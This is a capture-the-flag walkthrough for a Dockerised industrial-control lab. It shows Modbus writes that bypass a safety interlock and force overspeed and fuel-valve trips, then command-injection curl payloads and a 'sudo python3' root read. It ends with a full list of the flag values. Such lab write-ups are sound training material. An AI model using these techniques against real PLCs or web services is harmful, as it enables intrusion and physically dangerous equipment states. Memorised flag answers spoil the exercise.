# Live Walkthrough (verified 2027-01-01)

This is a real, as-performed walkthrough of every flag in this box,
written after building the Docker image, running it with a test
`CTF_SECRET`, and solving every flag for real against the live
container: real Modbus TCP reads and writes against a real
from-scratch, spec-faithful Modbus server (including real writes that
drive the PLC's own background governor logic into two genuinely
unsafe simulated states), a real legacy Report-Slave-ID call, and a
real unsanitized OS command injection through the HMI's diagnostic
tool, ending in a real GTFOBins `sudo python3` root read. Nothing
below is simulated.

## Before you start

```bash
cd docker
docker build -t fl-engineroom -f Dockerfile ..
docker run -d -e CTF_SECRET=<any-string> -p 502:502 -p 8080:8080 fl-engineroom
```
Any real Modbus client works -- `pymodbus`, `mbpoll`, Wireshark's own
dissector, or this repo's `vm/scripts/modbus_verify_tool.py` (used for
every step below, run directly against the Docker container's
forwarded ports).

## Flags 1-3 -- Modbus recon, zero authentication

Modbus TCP has never had authentication in thirty years of real
industrial use, and this box doesn't add any:

```
FC03 (Read Holding Registers) @10-49  -> PLC asset-tag ASCII string
  1: HLC{3b0611e1c9}

FC01 (Read Coils) @100-219 (120 coils, bit-packed ASCII)
  2: HLC{f4ba9deddc}

FC04 (Read Input Registers) @40-79 -> maintenance-log ASCII string
  3: HLC{15faa3adae}
```

## Flags 4 and 5 -- forcing two real unsafe conditions

Real writes against the real running governor loop -- not a canned
response, the controller genuinely reacts:

```
FC05 write coil 2  = 1   # bypass the safety interlock
FC06 write reg   0  = 1400  # push the RPM setpoint well past safe max
FC05 write coil 1  = 1   # open the fuel valve
```

Polling holding registers `60-99` after the interlock bypass + unsafe
RPM setpoint shows the controller's own overspeed-trip logic writing a
flag into what were blank registers:
```
4: HLC{f0c186ab47}
```
Polling holding registers `110-149` after also opening the fuel valve
(with RPM still elevated and the interlock still bypassed) shows the
second, distinct unsafe-fuel/RPM trip:
```
5: HLC{fc3bc5b438}
```

## Flag 6 -- a second, distinct real Modbus vector

Function code `0x11` (Report Slave ID) -- a real, if legacy, function
used by serial-to-Ethernet RTU gateways to self-identify, with a
completely different request/response shape (no address/quantity
fields) from the register/coil access above:
```
6: HLC{45559ee07f}
```

## Flag 7 -- the HMI dashboard's own ops note

```
$ curl http://<host>:8080/
```
An HTML comment left in by whoever built the Engine Room Control
Panel admits the `/maintenance` diagnostic console (also hinted at in
`robots.txt`) was never supposed to stay reachable past the yard
period -- and leaks a flag in the same note:
```
7: HLC{44e84a5de4}
```

## Flags 8 and 9 -- real OS command injection

`/maintenance`'s "Run Diagnostic" tool builds a `ping` command
directly from the submitted `host` field with **no sanitization at
all**:
```
$ curl -d 'host=127.0.0.1; cat /home/hmi/user.txt' http://<host>:8080/maintenance
8: HLC{3ca9ef01c7}

$ curl -d 'host=127.0.0.1; cat /home/hmi/notes.txt' http://<host>:8080/maintenance
```
`notes.txt` (and flag 9) describes a passwordless `sudo` grant on a
Python interpreter, handed out for a one-off inventory script years
ago and never narrowed:
```
9: HLC{5f530a30f3}
```

## Flag 10 -- root, over the same injection channel

The real GTFOBins Python escalation, run through the exact same
unsanitized `host` field -- no separate login ever needed:
```
$ curl -d 'host=127.0.0.1; sudo python3 -c "print(open(\"/root/root.txt\").read())"' \
    http://<host>:8080/maintenance
10: HLC{8f883aa6e3}
```

All 10 flags: `HLC{3b0611e1c9}`, `HLC{f4ba9deddc}`, `HLC{15faa3adae}`,
`HLC{f0c186ab47}`, `HLC{fc3bc5b438}`, `HLC{45559ee07f}`,
`HLC{44e84a5de4}`, `HLC{3ca9ef01c7}`, `HLC{5f530a30f3}`,
`HLC{8f883aa6e3}` (values shown are from a local test run with
`CTF_SECRET=testsecret123` -- a real instance's flags will differ,
same technique applies).
